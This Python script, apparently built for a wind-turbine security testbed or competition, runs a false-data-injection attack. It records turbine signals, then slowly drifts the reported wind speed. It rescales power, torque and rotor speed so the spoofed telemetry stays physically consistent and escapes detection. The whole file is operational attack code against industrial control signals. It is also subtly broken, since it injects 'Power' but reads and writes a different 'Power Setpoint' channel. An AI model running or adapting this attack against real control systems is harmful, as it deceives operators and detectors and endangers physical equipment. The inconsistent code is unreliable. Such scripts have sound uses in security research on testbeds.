import time

from AttackInterface import AttackInterface

import logging
import math

N_TURBINES = 9


class SlowWindSpeedDrift:
    """
    Slowly biases the reported *Wind Speed* for selected turbines and rewrites
    the correlated Power / Generator Torque (and optionally Rotor Speed) so the
    spoofed signals stay physically consistent with one another.

    Physics used (Region II, i.e. below rated wind speed), with p ~= power_exp:

        Aero power     P       ~ C_p * 0.5 * rho * A * U^3      -> P   ~ U^p
        Tip-speed lock omega_r ~ U                              -> w   ~ U^(p/3)
        Torque law     tau     ~ omega_r^2 ~ U^2                -> tau ~ U^(2p/3)
        Power balance  P       = N * omega_r * tau              (exact identity)

    The attack reports a fake wind speed U_fake while the turbine keeps running
    on the real wind U_real. Let r = U_fake / U_real. We rescale the other
    channels by powers of r so the *reported* bundle satisfies the relations
    above:

      * spoof_rotor = True  (recommended for full stealth):
            Power        *= r^p
            Torque       *= r^(2p/3)
            Rotor Speed  *= r^(p/3)
        -> power-curve (P~U^3), tip-speed-ratio (w~U) AND the exact power
           balance P = N*w*tau are all preserved simultaneously.

      * spoof_rotor = False (only Power + Torque touched, as literally asked):
            Power  *= r^p
            Torque *= r^p          (same factor as Power)
        -> the exact identity P = N*w*tau still holds because rotor speed is
           left at its real value and both P and tau scale together. BUT the
           rotor-speed/wind-speed (tip-speed-ratio) relationship is now broken,
           so a detector that cross-checks rotor speed against wind speed could
           still flag it. Use this only if you must keep the attacked-signal
           count minimal.

    Region III note: above rated wind speed, Power, Rotor Speed and Torque
    saturate (pitch takes over) and the cubic model no longer holds. Keep the
    drift modest so you stay in Region II, and/or set `rated_power` to clamp the
    reported Power at the rated value.
    """

    def __init__(self, turbines=range(N_TURBINES),
                 record_s=5.0, drift_rate=0.15, max_offset=4.0,
                 osc_amp=0.6, osc_period_s=20.0, phase_step=0.7,
                 spoof_power=True, spoof_torque=True, spoof_rotor=False,
                 power_exp=3.0, factor_clip=(0.25, 4.0),
                 rated_power=None, min_real_speed=0.5):
        """
        turbines      : iterable of turbine indices (0-8) to target
        record_s      : seconds spent only listening before the attack starts
        drift_rate    : slow mean trend on wind speed, m/s per second
        max_offset    : cap on the *drift* component (meander adds on top), m/s
        osc_amp       : meander/turbulence amplitude in m/s
        osc_period_s  : main meander period in seconds
        phase_step    : per-turbine phase shift (rad) so turbines decorrelate
        spoof_power   : also inject a Power consistent with the fake wind speed
        spoof_torque  : also inject a Generator Torque consistent with it
        spoof_rotor   : also inject a Rotor Speed (keeps tip-speed-ratio valid)
        power_exp     : exponent p in P ~ U^p (3.0 = simple cubic theory)
        factor_clip   : (lo, hi) clamp applied to every rescale factor
        rated_power   : optional absolute cap on reported Power (Region III)
        min_real_speed: floor on real wind speed used in the ratio (avoid /0)
        """
        self.signal = "Wind Speed"
        self.turbines = list(turbines)
        self.record_s = record_s
        self.drift_rate = drift_rate
        self.max_offset = max_offset
        self.osc_amp = osc_amp
        self.osc_period_s = osc_period_s
        self.phase_step = phase_step

        self.spoof_power = spoof_power
        self.spoof_torque = spoof_torque
        self.spoof_rotor = spoof_rotor
        self.power_exp = power_exp
        self.factor_clip = factor_clip
        self.rated_power = rated_power
        self.min_real_speed = min_real_speed

        # Exponents derived from the chosen consistency model.
        if self.spoof_rotor:
            self.rotor_exp = power_exp / 3.0      # omega_r ~ U
            self.torque_exp = 2.0 * power_exp / 3.0  # tau ~ U^2
        else:
            self.rotor_exp = 0.0                  # rotor untouched
            self.torque_exp = power_exp           # tau scales like P (balance)

        # Plain running average of wind speed per turbine.
        self._sum = [0.0] * N_TURBINES
        self._count = [0] * N_TURBINES
        self.baseline = [0.0] * N_TURBINES
        self._locked = False
        self._last_log = 0.0

    # ---- signal sets we need on the wire -------------------------------
    def _rescaled_signals(self):
        sigs = []
        if self.spoof_power:
            sigs.append("Power")
        if self.spoof_torque:
            sigs.append("Generator Torque")
        if self.spoof_rotor:
            sigs.append("Rotor Speed")
        return sigs

    def tap_signals(self):
        # We need the real value of every channel we rescale, plus wind speed.
        return list(dict.fromkeys([self.signal] + self._rescaled_signals()))

    def fdi_signals(self):
        return list(dict.fromkeys([self.signal] + self._rescaled_signals()))

    def _lock_baseline(self):
        for i in self.turbines:
            n = self._count[i]
            if n == 0:
                logging.warning("No samples for %s turbine %d - is it tapped?",
                                self.signal, i + 1)
                continue
            self.baseline[i] = self._sum[i] / n
        self._locked = True
        logging.info("Baseline locked after %.1fs: %s", self.record_s,
                     [round(self.baseline[i], 2) for i in self.turbines])

    def _meander(self, t, i):
        """Gust-like wander: main swing + faster wiggle. Per-turbine phase."""
        w = 2.0 * math.pi / self.osc_period_s
        phase = i * self.phase_step
        swing = math.sin(w * t + phase) + 0.35 * math.sin(2.7 * w * t + 2.0 * phase)
        return self.osc_amp * swing

    def _clip(self, factor):
        lo, hi = self.factor_clip
        return max(lo, min(hi, factor))

    def __call__(self, data_received, attacks, time_ms):
        t = time_ms / 1000.0

        # ---- RECORD ----------------------------------------------------
        if t < self.record_s:
            time.sleep(2)
            for i in self.turbines:
                v = data_received[self.signal][i]
                self._sum[i] += v
                self._count[i] += 1
                attacks[self.signal][i] = v          # echo through, stay invisible
            for s in self._rescaled_signals():
                for i in self.turbines:
                    attacks[s][i] = data_received[s][i]   # echo real values
            return

        if not self._locked:
            self._lock_baseline()

        # ---- DRIFT + MEANDER (wind speed) + CONSISTENT P / TAU / W ------
        t_attack = t - self.record_s
        drift = self.drift_rate * t_attack
        drift = max(-self.max_offset, min(self.max_offset, drift))

        last_pf = 1.0
        for i in self.turbines:
            offset = drift + self._meander(t_attack, i)

            real_speed = data_received[self.signal][i]
            fake_speed = max(0.0, self.baseline[i] + offset)
            attacks[self.signal][i] = fake_speed

            # Ratio that drives every other channel. Guard against tiny/idle U.
            denom = max(real_speed, self.min_real_speed)
            r = fake_speed / denom if math.isfinite(real_speed) else 1.0

            if self.spoof_power:
                real_pow = data_received["Power Setpoint"][i]
                if math.isfinite(real_pow):
                    pf = self._clip(r ** self.power_exp)
                    new_pow = real_pow * pf
                    if self.rated_power is not None:
                        new_pow = min(new_pow, self.rated_power)
                    attacks["Power Setpoint"][i] = new_pow
                    last_pf = pf

            if self.spoof_torque:
                real_tau = data_received["Generator Torque"][i]
                if math.isfinite(real_tau):
                    tf = self._clip(r ** self.torque_exp)
                    attacks["Generator Torque"][i] = real_tau * tf

            if self.spoof_rotor:
                real_w = data_received["Rotor Speed"][i]
                if math.isfinite(real_w):
                    wf = self._clip(r ** self.rotor_exp)
                    attacks["Rotor Speed"][i] = real_w * wf

        if t - self._last_log >= 1.0:
            self._last_log = t
            i0 = self.turbines[0]
            total = drift + self._meander(t_attack, i0)
            logging.info("t=%.1fs  drift=%+.2f m/s  spd_off[t%d]=%+.2f  pwr_factor=%.3f",
                         t, drift, i0 + 1, total, last_pf)


def turbine_mask(turbines):
    """Build the 9-element 0/1 mask the interface expects."""
    targets = set(turbines)
    return [1 if i in targets else 0 for i in range(N_TURBINES)]


if __name__ == "__main__":
    SERVER_IP = "172.19.3.220"
    PORT = 9002

    attacker = SlowWindSpeedDrift(
        turbines=range(N_TURBINES),     # or e.g. [0, 1, 2] to target a few
        record_s=5.0,                   # listen-only window
        drift_rate=0.15,                # m/s per second mean trend
        max_offset=4.0,                 # cap on the drift component (m/s)
        osc_amp=0.6,                    # +/- m/s of gust-like meander
        osc_period_s=20.0,              # main meander period
        phase_step=0.7,                 # per-turbine phase shift (rad)
        spoof_power=True,               # keep Power consistent with fake speed
        spoof_torque=False,              # keep Generator Torque consistent
        spoof_rotor=True,              # True -> also fix Rotor Speed (full stealth)
        power_exp=3.0,                  # P ~ U^p
        factor_clip=(0.25, 4.0),        # clamp on every rescale factor
        rated_power=None,               # set to rated power to model Region III
    )
    mask = turbine_mask(attacker.turbines)

    try:
        attack_interface = AttackInterface()
        attack_interface.connect(SERVER_IP, PORT)
        attack_interface.configure(team_name="PythonAttackClient")

        # Tap what we record + what the power/torque model needs; FDI what we overwrite.
        attack_interface.tap_communication(attacker.tap_signals(), mask)
        attack_interface.fdi_communication(attacker.fdi_signals(), mask)

        print("Recording baseline, then drifting the wind speed. Ctrl+C to stop.")
        attack_interface.start(attacker)

    except KeyboardInterrupt:
        attack_interface.stop()
    print("Attack interface stopped.")